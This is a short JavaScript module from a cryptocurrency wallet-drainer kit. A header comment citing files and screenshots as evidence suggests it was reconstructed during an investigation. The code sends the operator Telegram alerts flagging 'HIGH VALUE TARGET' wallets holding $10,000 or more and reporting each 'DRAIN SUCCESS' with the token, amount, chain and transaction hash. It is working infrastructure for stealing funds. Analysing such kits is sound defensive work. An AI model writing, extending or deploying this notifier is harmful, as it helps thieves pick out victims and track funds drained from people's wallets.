/**
 * UTIL: Telegram Notify — Drain alerts to operator's Telegram
 * CONFIRMED — Evidence: File 08 (Telegram Bot integration), Telegram screenshots.
 */
const TelegramBot = require("node-telegram-bot-api");

const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID   = process.env.TELEGRAM_ADMIN_CHAT_ID;

let bot = null;
if (BOT_TOKEN) {
  bot = new TelegramBot(BOT_TOKEN, { polling: false });
}

async function notifyTelegram(message) {
  if (!bot || !CHAT_ID) return;
  try {
    await bot.sendMessage(CHAT_ID, message, { parse_mode: "HTML" });
  } catch (err) {
    console.error("[telegram]", err.message);
  }
}

async function notifyHighValue(wallet, totalUsd) {
  if (totalUsd >= 10000) {
    await notifyTelegram(
      `HIGH VALUE TARGET\n` +
      `Wallet: ${wallet}\n` +
      `Total: $${totalUsd.toLocaleString()}`
    );
  }
}

async function notifyDrainSuccess(token, amount, txHash, chain) {
  await notifyTelegram(
    `DRAIN SUCCESS\n` +
    `Token: ${token}\nAmount: ${amount}\n` +
    `Chain: ${chain}\nTx: ${txHash}`
  );
}

module.exports = { notifyTelegram, notifyHighValue, notifyDrainSuccess };
